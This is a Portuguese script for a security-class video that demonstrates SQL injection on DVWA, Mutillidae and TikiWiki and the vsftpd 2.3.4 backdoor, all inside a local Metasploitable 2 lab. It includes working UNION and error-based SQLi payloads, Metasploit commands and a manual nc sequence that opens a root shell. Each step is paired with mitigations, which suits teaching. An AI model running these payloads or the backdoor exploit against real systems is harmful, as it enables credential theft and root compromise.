# Roteiro do vídeo — 3 sites SQLi + exploit (5–8 min)

**Duração alvo:** 6–7 minutos (limite 8)
**Formato:** mostrar os **resultados** e narrar **como foram obtidos**; não é necessário
digitar todos os comandos ao vivo.
**Resolução:** 1920×1080; terminal com fonte 16–18 pt; navegador com zoom 125–150%.
**Ferramenta:** QuickTime Player (Arquivo → Nova Gravação de Tela) ou `Cmd+Shift+5`.

> **Ideia central:** o vídeo mostra **3 sites vulneráveis diferentes** da VM
> **Metasploitable 2 real** (DVWA, Mutillidae e TikiWiki) e **1 exploit** clássico
> (vsftpd 2.3.4). Para cada site, aparece o resultado na tela e a narração explica o
> payload e a causa da falha. O exploit é mostrado no terminal.

---

## Antes de gravar (checklist)

No macOS, na pasta `sql_injection/`:

- [ ] VM Metasploitable rodando: `bash scripts/iniciar_metasploitable.sh`
- [ ] Kali rodando: `limactl list`
- [ ] Alvos respondendo:
      `curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8081/dvwa/login.php`
      (esperado `200`)
- [ ] Evidências já geradas: `bash scripts/coletar_resultados.sh`
- [ ] Browser com as abas já abertas (DVWA logado, Mutillidae e TikiWiki com os payloads)
- [ ] Terminal da Kali aberto para o exploit
- [ ] Microfone testado e notificações do macOS desligadas

> **Dica:** grave primeiro o exploit (terminal) e depois os sites (navegador), ou faça tudo
> em uma única tomada. Se algum site falhar ao vivo, mostre o arquivo
> `evidencias/resumo-metasploitable.txt` e explique o resultado já capturado.

---

## Linha do tempo

| Tempo | Bloco | Tela |
|---|---|---|
| 0:00–0:35 | Abertura e laboratório | Terminal macOS + Kali |
| 0:35–2:05 | **Site 1 — DVWA** (UNION-based) | Navegador |
| 2:05–3:25 | **Site 2 — Mutillidae** (UNION-based) | Navegador |
| 3:25–4:40 | **Site 3 — TikiWiki** (error-based) | Navegador |
| 4:40–6:20 | **Exploit — vsftpd 2.3.4** | Terminal Kali |
| 6:20–7:00 | Conclusão e mitigações | Terminal/evidências |

---

## 0:00–0:35 — Abertura e laboratório

**Tela:** terminal do macOS na pasta `sql_injection/`.

```bash
limactl list
ps -p "$(cat metasploitable/qemu.pid)" -o pid,command | head -2
```

**Fale (≈30 s):**

- “Nesta atividade eu uso uma **VM Metasploitable 2 real**, rodando em QEMU no macOS, e uma
  **VM Kali Linux** atacando pela rede local.”
- “A Metasploitable publica os serviços nas portas `8081` (HTTP), `2121` (FTP) e `6200`
  (backdoor do vsftpd) do host; a Kali acessa pelo gateway `192.168.5.2`.”
- “Vou mostrar **três sites vulneráveis distintos** — DVWA, Mutillidae e TikiWiki — e depois
  um **exploit** com o Metasploit.”

> Se quiser, mostre rapidamente a página inicial da Metasploitable no navegador:
> `http://127.0.0.1:8081/`.

---

## 0:35–2:05 — Site 1: DVWA (UNION-based)

**Tela:** navegador, já logado no DVWA e com a página de SQL Injection aberta.

1. Abra `http://127.0.0.1:8081/dvwa/login.php` e autentique com **`admin` / `password`**
   (faça isso **antes** de gravar).
2. Em **DVWA Security**, selecione **low** e clique em **Submit** (antes de gravar).
3. Abra **SQL Injection** (`/dvwa/vulnerabilities/sqli/`).
4. No campo *User ID*, deixe o payload já digitado (ou cole durante o vídeo):

```sql
1' UNION SELECT user,password FROM users-- -
```

5. Clique em **Submit** e mostre a tabela com os 5 usuários e hashes MD5.

**Fale (≈1 min 20 s):**

- “O DVWA está no nível **low**. O parâmetro `id` é concatenado diretamente na consulta:
  `SELECT first_name, last_name FROM users WHERE user_id = '$id'`.”
- “O payload fecha a string com `'`, usa `UNION SELECT` com **duas colunas** — as mesmas duas
  colunas da consulta original — e comenta o resto com `-- -`.”
- “A aplicação devolve a tabela `users` inteira: `admin`, `gordonb`, `1337`, `pablo` e
  `smithy`, com os hashes MD5.”
- “Os hashes são **MD5 sem salt**; `5f4dcc3b5aa765d61d8327deb882cf99` é a senha `password`.
  Isso mostra o impacto: vazamento direto de credenciais.”
- “A causa é a **concatenação de entrada na string SQL**; a correção é usar
  **prepared statements** e validar o tipo do parâmetro.”

> **Alternativa no terminal:** mostre a saída do bloco “SITE 1 — DVWA” em
> `evidencias/resumo-metasploitable.txt`, que traz o mesmo resultado.

---

## 2:05–3:25 — Site 2: Mutillidae (UNION-based em `user-info.php`)

**Tela:** navegador, na URL abaixo (o payload já vai na URL; o navegador mostra o resultado):

```text
http://127.0.0.1:8081/mutillidae/index.php?page=user-info.php&username=%27%20UNION%20SELECT%201%2Cconcat(0x424547494e3a%2Cusername%2C0x3a%2Cpassword%2C0x3a454e44)%2C3%2C4%2C5%20FROM%20owasp10.accounts--%20-
```

**Payload (para narrar):**

```sql
' UNION SELECT 1,concat(0x424547494e3a,username,0x3a,password,0x3a454e44),3,4,5
FROM owasp10.accounts-- -
```

**Fale (≈1 min 20 s):**

- “O Mutillidae é o segundo site, também no Metasploitable. O ponto vulnerável é o
  **User Info**: o campo `username` entra direto na consulta
  `SELECT * FROM accounts WHERE username = '$username' AND password = '$password'`.”
- “A consulta original tem **5 colunas**. O `UNION SELECT 1, ..., 5` completa as cinco; a
  segunda coluna é a que aparece como *Username* na tela.”
- “Eu uso `concat` com os marcadores `BEGIN:` e `:END` para deixar o resultado visível e
  fácil de ler; a tabela é `owasp10.accounts`.”
- “O resultado mostra **usuários, senhas e assinaturas** — por exemplo, `admin` e
  `adminpass` — direto do banco `owasp10`.”
- “De novo, a raiz é a concatenação de SQL; a correção é parametrizar a consulta e não
  exibir mensagens detalhadas do banco.”

> **Alternativa no terminal:** bloco “SITE 2 — Mutillidae” em
> `evidencias/resumo-metasploitable.txt`.

---

## 3:25–4:40 — Site 3: TikiWiki (error-based SQLi em `sort_mode`)

**Tela:** navegador, na URL abaixo:

```text
http://127.0.0.1:8081/tikiwiki/tiki-listpages.php?find=%27&search=find&sort_mode=1
```

**Fale (≈1 min 15 s):**

- “O terceiro site é o **TikiWiki**, um CMS antigo que também vem no Metasploitable 2.”
- “O parâmetro `sort_mode` é usado para montar o `ORDER BY` da consulta. Quando eu envio
  uma aspa simples em `find` (ou um valor inválido em `sort_mode`), a aplicação gera um
  **erro de SQL** e exibe o **stack trace** com a configuração do banco.”
- “Role a página até a linha que mostra o **usuário e a senha do MySQL** (`dbuser`,
  `dbpass` ou `password`). Esse é o resultado do SQLi: **divulgação de credenciais do banco
  por erro**.”
- “Com essas credenciais, um atacante pode se conectar ao MySQL e ler ou alterar o banco
  inteiro. A falha é **error-based / information disclosure**; a correção é usar consultas
  parametrizadas, **não exibir erros do SGBD** ao usuário e restringir o usuário do banco.”
- “O Metasploit tem um módulo auxiliar para esse vetor:
  `auxiliary/admin/tikiwiki/tikidblib`; ele automatiza justamente o vazamento das
  credenciais pelo erro do `sort_mode`.”

> **Alternativa no terminal:** bloco “SITE 3 — TikiWiki” em
> `evidencias/resumo-metasploitable.txt`. Se o erro não aparecer, tente
> `/tikiwiki-old/` no lugar de `/tikiwiki/`.

---

## 4:40–6:20 — Exploit: vsftpd 2.3.4 backdoor (Metasploit)

**Tela:** terminal do macOS (o comando entra na Kali) ou terminal da Kali, se preferir o
modo manual do apêndice.

**Fale (≈20 s) antes de rodar:**

- “Além do SQL Injection, a atividade pede **uso de exploit**. O alvo é o **vsftpd 2.3.4**
  do Metasploitable, que ficou famoso por um **backdoor** introduzido no código-fonte.”
- “Quando o cliente envia um usuário terminado em `:)`, o vsftpd abre uma **shell como
  root** na porta **6200**.”

No **macOS**, na pasta `sql_injection/`, execute:

```bash
limactl shell kali bash -s < scripts/executar_exploit_vsftpd.sh
```

> Durante a gravação, o mais simples é rodar o comando acima no terminal do macOS e mostrar
> a saída. Se preferir fazer ao vivo na Kali, use os comandos manuais do apêndice.

**Mostre na saída:**

```text
[+] 192.168.5.2:2121 - The target appears to be vulnerable...
[*] Command shell session 1 opened...
uid=0(root) gid=0(root) groups=0(root)
hostname -> metasploitable
Linux metasploitable 2.6.24-16-server ...
```

**Fale (≈1 min):**

- “O módulo `exploit/unix/ftp/vsftpd_234_backdoor` envia o `USER` malicioso, o vsftpd abre
  a porta `6200` e o Metasploit conecta nela.”
- “A sessão roda como **root** — o serviço FTP era executado com privilégios máximos. Com
  isso, o atacante lê arquivos, altera o sistema e pode persistir.”
- “A correção é **atualizar o vsftpd** (o backdoor foi introduzido na versão 2.3.4 e
  removido depois), não rodar serviços como root e monitorar conexões na porta 6200.”
- “Esse é um exploit clássico do Metasploitable 2 e complementa os três SQLi.”

---

## 6:20–7:00 — Conclusão e mitigações

**Tela:** terminal com o resumo das evidências (ou role o arquivo):

```bash
less evidencias/resumo-metasploitable.txt
```

**Fale (≈40 s):**

- “Resumo: **3 sites distintos** — DVWA, Mutillidae e TikiWiki — com SQL Injection
  comprovada, e **1 exploit** vsftpd 2.3.4 com shell de root.”
- “As causas se repetem: **entrada concatenada em SQL**, **erros detalhados expostos** e
  **serviço desatualizado/credencial fraca**.”
- “Mitigações: **prepared statements**, validação de entrada, **menor privilégio** no banco,
  não exibir erros do SGBD, **atualizar/patchar** serviços e monitorar a rede.”
- “Todo o laboratório foi local e autorizado; as evidências e os scripts estão na pasta.”

---

## Apêndice — comandos manuais do exploit (opcional)

Na Kali:

```bash
msfconsole -q
```

Dentro do `msfconsole`:

```text
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.5.2
set RPORT 2121
set PAYLOAD cmd/unix/interact
check
exploit
```

Quando a sessão abrir:

```text
id
hostname
uname -a
whoami
exit
```

Ou, sem Metasploit (prova do backdoor):

```bash
printf 'USER test:)\r\nPASS test\r\n' | nc -w 5 192.168.5.2 2121
nc -v 192.168.5.2 6200
```

---

## Apêndice — resultados já capturados (fallback)

Se algum site não abrir durante a gravação, mostre o arquivo
`evidencias/resumo-metasploitable.txt`. Ele contém, em sequência:

1. **DVWA** — payload UNION e a tabela de usuários/hashes.
2. **Mutillidae** — payload UNION e as credenciais de `owasp10.accounts`.
3. **TikiWiki** — erro SQL e as credenciais do banco.
4. **vsftpd** — `check`, sessão aberta e `uid=0(root)`.

Isso permite gravar o vídeo mesmo que a VM esteja lenta no momento.
